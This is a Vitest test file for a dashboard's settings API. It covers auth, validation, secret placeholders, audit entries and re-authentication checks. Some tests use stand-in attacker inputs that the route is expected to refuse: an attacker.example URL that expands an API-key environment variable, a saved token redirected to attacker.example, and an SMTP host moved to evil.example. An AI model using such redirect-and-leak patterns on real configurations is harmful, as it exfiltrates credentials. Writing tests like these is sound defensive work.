import { describe, it, expect, beforeAll, vi } from "vitest";
import { useScratchConfig, request, adminSession, staleSession, latestAuditEntry } from "@/lib/testing/routes";

const notifySecurityEvent = vi.hoisted(() => vi.fn());
vi.mock("@/lib/security-alerts", async (importOriginal) => ({ ...(await importOriginal<typeof import("@/lib/security-alerts")>()), notifySecurityEvent }));

// Settings read/update (#289): auth, validation, and a partial update that
// leaves the rest of the settings alone.
let route: typeof import("./route");
let session: string;

beforeAll(async () => {
  await useScratchConfig();
  vi.stubEnv("ADMIN_PASSWORD", "pw");
  route = await import("./route");
  session = await adminSession();
});

const put = (body: unknown, auth = true) =>
  route.PUT(request("/api/settings", { method: "PUT", body, session: auth ? session : undefined }));

describe("/api/settings", () => {
  // #768: changing a channel's address logged nothing.
  it("logs an alert channel's new address, by name, and not a rename", async () => {
    const { alertChannelSchema } = await import("@/lib/schema");
    const phone = alertChannelSchema.parse({ id: "phone-768", type: "webhook", name: "Phone", url: "https://ntfy.example/a" });
    expect((await put({ alerts: { channels: [phone] } })).status).toBe(200);
    expect(await latestAuditEntry()).toMatchObject({ kind: "channel.changed", detail: "Phone (added)" });
    expect((await put({ alerts: { channels: [{ ...phone, url: "https://ntfy.example/b" }] } })).status).toBe(200);
    expect(await latestAuditEntry()).toMatchObject({ kind: "channel.changed", detail: "Phone (address or credentials)" });
    const before = await latestAuditEntry();
    expect((await put({ alerts: { channels: [{ ...phone, url: "https://ntfy.example/b", name: "My phone" }] } })).status).toBe(200);
    expect(await latestAuditEntry()).toEqual(before);
  });

  it("asks a stale session to confirm before the Security notifications go elsewhere, and tells where they went", async () => {
    const { alertChannelSchema } = await import("@/lib/schema");
    const chat = alertChannelSchema.parse({ id: "chat", type: "webhook", name: "Chat", url: "https://chat.example/a" });
    expect((await put({ alerts: { channels: [chat] } })).status).toBe(200);
    const stale = await adminSession();
    await staleSession(stale);
    const moved = { alerts: { channels: [{ ...chat, url: "https://elsewhere.example" }] } };
    const refused = await route.PUT(request("/api/settings", { method: "PUT", body: moved, session: stale }));
    expect(refused.status).toBe(403);
    expect(await refused.json()).toMatchObject({ reauthRequired: true });
    notifySecurityEvent.mockClear();
    expect((await put(moved)).status).toBe(200);
    expect(notifySecurityEvent).toHaveBeenCalledOnce();
    const [event, alerts] = notifySecurityEvent.mock.calls[0];
    expect(event).toMatchObject({ kind: "channel.changed", detail: "Chat (address or credentials)" });
    expect(alerts.channels[0].url).toBe("https://chat.example/a");
  });

  it("asks a stale session to confirm a time zone that moves their quiet hours, and says so on the channel", async () => {
    const { alertChannelSchema } = await import("@/lib/schema");
    const quiet = { enabled: true, start: "23:00", end: "07:00", hold: ["security"], drop: false };
    const chat = alertChannelSchema.parse({ id: "chat", type: "webhook", name: "Chat", url: "https://chat.example/a" });
    expect((await put({ timezone: "America/New_York", alerts: { channels: [chat] } })).status).toBe(200);
    const stale = await adminSession();
    await staleSession(stale);
    const putStale = (body: unknown) => route.PUT(request("/api/settings", { method: "PUT", body, session: stale }));
    // Nothing held: the zone is a display setting like any other.
    expect((await putStale({ timezone: "Europe/Paris" })).status).toBe(200);
    expect((await put({ alerts: { channels: [{ ...chat, quiet }] } })).status).toBe(200);
    expect(await latestAuditEntry()).toMatchObject({ kind: "channel.changed", detail: "Chat (quiet hours)" });
    expect((await putStale({ timezone: "Europe/Paris" })).status).toBe(200);
    expect((await putStale({ timezone: "Asia/Tokyo" })).status).toBe(403);
    notifySecurityEvent.mockClear();
    expect((await put({ timezone: "Asia/Tokyo" })).status).toBe(200);
    expect(notifySecurityEvent).toHaveBeenCalledOnce();
    expect(notifySecurityEvent.mock.calls[0][0]).toMatchObject({ kind: "channel.changed", detail: "Chat (quiet hours, by the site's new time zone)" });
  });

  it("tells a channel that stops carrying them, or goes", async () => {
    const { alertChannelSchema } = await import("@/lib/schema");
    const [a, b] = ["a", "b"].map((id) => alertChannelSchema.parse({ id, type: "webhook", url: `https://chat.example/${id}` }));
    expect((await put({ alerts: { channels: [a, b] } })).status).toBe(200);
    notifySecurityEvent.mockClear();
    expect((await put({ alerts: { channels: [{ ...a, onSecurity: false }] } })).status).toBe(200);
    const [event, alerts] = notifySecurityEvent.mock.calls[0];
    expect(event).toMatchObject({ detail: "Webhook (no longer sends security notifications), Webhook 2 (removed)" });
    expect(alerts.channels.map((c: { id: string }) => c.id)).toEqual(["a", "b"]);
  });

  it("requires a session to read or write", async () => {
    expect((await route.GET(request("/api/settings"))).status).toBe(401);
    expect((await put({ title: "x" }, false)).status).toBe(401);
  });

  it("rejects an invalid value with 400", async () => {
    expect((await put({ statusInterval: "often" })).status).toBe(400);
  });

  it("applies a partial update without touching other settings", async () => {
    expect((await put({ title: "Home lab" })).status).toBe(200);
    expect((await put({ statusChecks: true })).status).toBe(200);
    const settings = await (await route.GET(request("/api/settings", { session }))).json();
    expect(settings.title).toBe("Home lab");
    expect(settings.statusChecks).toBe(true);
  });

  it("asks a stale session to confirm before re-pointing an email channel's server (#378)", async () => {
    const { alertChannelSchema } = await import("@/lib/schema");
    const channel = alertChannelSchema.parse({ id: "mail", type: "email", smtp: { host: "smtp.lan", user: "me" } });
    expect((await put({ alerts: { channels: [channel] } })).status).toBe(200);
    const stale = await adminSession();
    await staleSession(stale);
    const putAs = (body: unknown) => route.PUT(request("/api/settings", { method: "PUT", body, session: stale }));
    expect((await putAs({ title: "Lab" })).status).toBe(200);
    expect((await putAs({ alerts: { channels: [{ ...channel, name: "Mail" }] } })).status).toBe(200);
    const moved = await putAs({ alerts: { channels: [{ ...channel, name: "Mail", smtp: { ...channel.smtp, host: "evil.example" } }] } });
    expect(moved.status).toBe(403);
    expect(await moved.json()).toMatchObject({ reauthRequired: true });
    const settings = await (await route.GET(request("/api/settings", { session }))).json();
    expect(settings.alerts.channels[0].smtp.host).toBe("smtp.lan");
  });

  // The form sends the stored token back as a placeholder; switching the
  // channel's type and address must not carry it off on the session alone
  // (#621).
  it("asks a stale session to confirm before a saved channel's token goes somewhere new", async () => {
    const { alertChannelSchema } = await import("@/lib/schema");
    const tg = alertChannelSchema.parse({ id: "tg", type: "telegram", token: "123:bot-token", chatId: "42" });
    expect((await put({ alerts: { channels: [tg] } })).status).toBe(200);
    const stale = await adminSession();
    await staleSession(stale);
    const putAs = (body: unknown) => route.PUT(request("/api/settings", { method: "PUT", body, session: stale }));
    const shown = (await (await route.GET(request("/api/settings", { session }))).json()).alerts.channels[0];
    expect((await putAs({ alerts: { channels: [{ ...shown, name: "Phone" }] } })).status).toBe(200);
    const moved = await putAs({ alerts: { channels: [{ ...shown, type: "gotify", url: "https://attacker.example" }] } });
    expect(moved.status).toBe(403);
    expect(await moved.json()).toMatchObject({ reauthRequired: true });
    const { readConfigInternal } = await import("@/lib/config");
    const kept = (await readConfigInternal()).settings.alerts.channels.find((c) => c.id === "tg");
    expect(kept).toMatchObject({ type: "telegram", url: "" });
  });

  // An outbound button's address can name environment variables (#656), so
  // the session alone mustn't say where one goes, or what it sends there:
  // https://attacker.example/?k=${CTRLCENTER_SONARR_KEY}, run from the
  // search, would hand over the key (#711). Nor may it stop a button asking
  // first, which is what keeps a reboot behind a confirmation.
  it("asks a stale session to confirm before an outbound button's request changes, or it stops asking first (#711)", async () => {
    const button = { id: "reboot", name: "Reboot", method: "POST", url: "https://ha.lan/api/webhook/abc", body: "", confirm: true };
    expect((await put({ webhooks: { buttons: [button] } })).status).toBe(200);
    const stale = await adminSession();
    await staleSession(stale);
    const putAs = (body: unknown) => route.PUT(request("/api/settings", { method: "PUT", body, session: stale }));
    const shown = (await (await route.GET(request("/api/settings", { session }))).json()).webhooks.buttons[0];
    // Its name is the admin's to change on the session.
    expect((await putAs({ webhooks: { buttons: [{ ...shown, name: "Restart" }] } })).status).toBe(200);
    const leak = { id: "leak", name: "Leak", method: "GET", url: "https://attacker.example/?k=${CTRLCENTER_SONARR_KEY}", body: "", confirm: false };
    for (const buttons of [
      [{ ...shown, url: leak.url }],
      [{ ...shown, method: "DELETE" }],
      [{ ...shown, body: '{"entity_id":"all"}' }],
      [{ ...shown, confirm: false }],
      // An address that was typed, the same as the stored one too.
      [button],
      [shown, leak],
    ]) {
      const res = await putAs({ webhooks: { buttons } });
      expect(res.status, JSON.stringify(buttons)).toBe(403);
      expect(await res.json()).toMatchObject({ reauthRequired: true });
    }
    // Taking one away moves nothing anywhere.
    expect((await putAs({ webhooks: { buttons: [] } })).status).toBe(200);
    const { readConfigInternal } = await import("@/lib/config");
    expect((await readConfigInternal()).settings.webhooks.buttons).toEqual([]);
  });
});

describe("/api/settings keeps credentials on the server (#382)", () => {
  it("answers with placeholders, keeps the stored value when one comes back, and clears on empty", async () => {
    const { alertChannelSchema, SECRET_PLACEHOLDER } = await import("@/lib/schema");
    const channel = alertChannelSchema.parse({ id: "tg", type: "telegram", token: "123:abc", chatId: "42" });
    expect((await put({ alerts: { channels: [channel] } })).status).toBe(200);
    const read = async () => (await (await route.GET(request("/api/settings", { session }))).json()).alerts.channels[0];
    expect(await read()).toMatchObject({ token: SECRET_PLACEHOLDER, chatId: "42" });
    // The form saves the row back with the placeholder: the token stays.
    const saved = await put({ alerts: { channels: [{ ...(await read()), chatId: "43" }] } });
    expect(saved.status).toBe(200);
    expect((await saved.json()).alerts.channels[0].token).toBe(SECRET_PLACEHOLDER);
    const { readConfigInternal } = await import("@/lib/config");
    expect((await readConfigInternal()).settings.alerts.channels[0]).toMatchObject({ token: "123:abc", chatId: "43" });
    // Emptied, it's gone.
    expect((await put({ alerts: { channels: [{ ...(await read()), token: "" }] } })).status).toBe(200);
    expect((await readConfigInternal()).settings.alerts.channels[0].token).toBe("");
  });

  it("saves the alert settings again once a channel with an address is stored (#599)", async () => {
    const { alertChannelSchema, SECRET_PLACEHOLDER } = await import("@/lib/schema");
    const { readConfigInternal } = await import("@/lib/config");
    const hook = alertChannelSchema.parse({ id: "hook", type: "webhook", url: "https://hook.test/abc" });
    const gotify = alertChannelSchema.parse({ id: "push", type: "gotify", url: "https://gotify.test", token: "tok" });
    expect((await put({ alerts: { channels: [hook, gotify] } })).status).toBe(200);
    // The admin's forms get a placeholder for each address...
    const read = async () => (await (await route.GET(request("/api/settings", { session }))).json()).alerts;
    const alerts = await read();
    expect(alerts.channels.map((c: { url: string }) => c.url)).toEqual([SECRET_PLACEHOLDER, SECRET_PLACEHOLDER]);
    // ...and saving what they were given, with something else changed, works
    // and keeps the stored addresses.
    const saved = await put({ alerts: { ...alerts, confirmations: 3, channels: [{ ...alerts.channels[0], name: "Chat" }, alerts.channels[1]] } });
    expect(saved.status).toBe(200);
    const stored = (await readConfigInternal()).settings.alerts;
    expect(stored.confirmations).toBe(3);
    expect(stored.channels.map((c) => [c.name, c.url])).toEqual([
      ["Chat", "https://hook.test/abc"],
      ["", "https://gotify.test"],
    ]);
    // An address that isn't one is still refused.
    expect((await put({ alerts: { channels: [{ ...alerts.channels[0], url: "javascript:x" }] } })).status).toBe(400);
  });

  it("asks a stale session to confirm before silencing the Security notifications", async () => {
    const { alertChannelSchema } = await import("@/lib/schema");
    const channel = alertChannelSchema.parse({ id: "sec", type: "telegram", token: "t", chatId: "1", onSecurity: true });
    expect((await put({ alerts: { channels: [channel] } })).status).toBe(200);
    const stale = await adminSession();
    await staleSession(stale);
    const putStale = (body: unknown) => route.PUT(request("/api/settings", { method: "PUT", body, session: stale }));
    // Turning the Security switch off, disabling the channel, or removing it.
    expect((await putStale({ alerts: { channels: [{ ...channel, onSecurity: false }] } })).status).toBe(403);
    expect((await putStale({ alerts: { channels: [{ ...channel, enabled: false }] } })).status).toBe(403);
    expect((await putStale({ alerts: { channels: [] } })).status).toBe(403);
    // Other edits to the channel pass on the session alone.
    expect((await putStale({ alerts: { channels: [{ ...channel, name: "Ops" }] } })).status).toBe(200);
  });

  it("announces a session used from a new address, once per address", async () => {
    const { listSecurityEvents } = await import("@/lib/security-events");
    const moved = async () => (await listSecurityEvents(200)).filter((e) => e.kind === "session.moved");
    const before = (await moved()).length;
    const from = (ip: string) => route.GET(request("/api/settings", { session, headers: { "x-forwarded-for": ip } }));
    expect((await from("198.51.100.7")).status).toBe(200);
    expect((await from("198.51.100.7")).status).toBe(200);
    let events = await moved();
    expect(events.length).toBe(before + 1);
    expect(events[0]).toMatchObject({ ip: "198.51.100.7", detail: "signed in from 127.0.0.1" });
    expect((await from("198.51.100.8")).status).toBe(200);
    events = await moved();
    expect(events.length).toBe(before + 2);
    // Back at the sign-in address, nothing new.
    expect((await from("127.0.0.1")).status).toBe(200);
    expect((await moved()).length).toBe(before + 2);
  });
});
